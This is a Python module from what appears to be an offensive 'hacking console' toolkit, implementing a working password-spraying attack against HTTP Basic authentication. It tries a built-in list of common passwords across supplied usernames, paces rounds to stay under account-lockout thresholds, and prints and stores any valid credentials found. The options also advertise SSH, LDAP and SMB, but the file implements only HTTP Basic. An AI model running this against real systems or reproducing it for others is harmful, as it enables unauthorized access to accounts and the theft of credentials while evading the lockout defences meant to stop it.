# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_spray.py — NEW FILE. Password spraying across services.
import threading
import queue as _q
import time
import base64
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "cred_spray",
    "category": "creds",
    "description": "Password spray — same password against many users (low lockout risk)",
    "short_desc": "Password spray",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "SERVICE": "http_basic",  # http_basic | ssh | ldap | smb
    "USERS": "",              # comma-separated usernames
    "PASSWORDS": "Password1,Password123,Welcome1,Company1,Admin@123,Changeme1",
    "DELAY": "2",             # wait between spray rounds (avoid lockout)
    "LOCKOUT_THRESHOLD": "3", # stop if this many failures
}
REQUIRED = ["TARGET", "USERS"]

_lock = threading.Lock()
_state = {"hits": [], "failures": 0, "attempts": 0}


def _try_http_basic(client, url, user, password):
    creds = base64.b64encode(f"{user}:{password}".encode()).decode()
    r = client.get(url, headers={"Authorization": f"Basic {creds}"}, timeout=10)
    if r.ok and r.status == 200:
        return True
    return False


def run(options, findings=None):
    target = options["TARGET"].strip()
    service = options.get("SERVICE", "http_basic").lower()
    users = [u.strip() for u in options.get("USERS", "").split(",") if u.strip()]
    passwords = [p.strip() for p in options.get("PASSWORDS", "").split(",") if p.strip()]
    delay = float(options.get("DELAY", "2"))
    lockout = int(options.get("LOCKOUT_THRESHOLD", "3"))

    module("PASSWORD SPRAY")
    info(f"Target: {target}")
    info(f"Service: {service}")
    info(f"Users: {len(users)}  |  Passwords: {len(passwords)}")
    info(f"Delay between rounds: {delay}s (avoid lockout)")

    client = get_client(findings.workspace if findings else "default")

    if service == "http_basic":
        if not target.startswith("http"):
            target = "http://" + target
        info("testing HTTP Basic auth...")

        hits = 0
        for password in passwords:
            info(f"\n{C.CYAN}round: password = {password!r}{C.RESET}")
            for user in users:
                if _state["failures"] >= lockout * len(users):
                    warn(f"lockout threshold reached ({_state['failures']} failures) — stopping")
                    break
                try:
                    ok = _try_http_basic(client, target, user, password)
                    _state["attempts"] += 1
                    if ok:
                        found(f"VALID: {user}:{password}")
                        _state["hits"].append((user, password))
                        if findings:
                            findings.add_cred(user, password, target, service="http_basic")
                        hits += 1
                    else:
                        _state["failures"] += 1
                except Exception as e:
                    warn(f"  {user}: error {e}")
                time.sleep(0.1)
            if hits:
                success(f"Found {hits} credential(s) — stopping spray")
                break
            info(f"waiting {delay}s before next password...")
            time.sleep(delay)

    divider()
    if _state["hits"]:
        success(f"spray complete — {len(_state['hits'])} valid credential(s)")
        for u, p in _state["hits"]:
            print(f"  {C.GREEN}{u}:{p}{C.RESET}")
    else:
        info(f"spray complete — 0 hits ({_state['attempts']} attempts)")
        info("note: spray a small password set (3-5) first — avoid account lockouts")
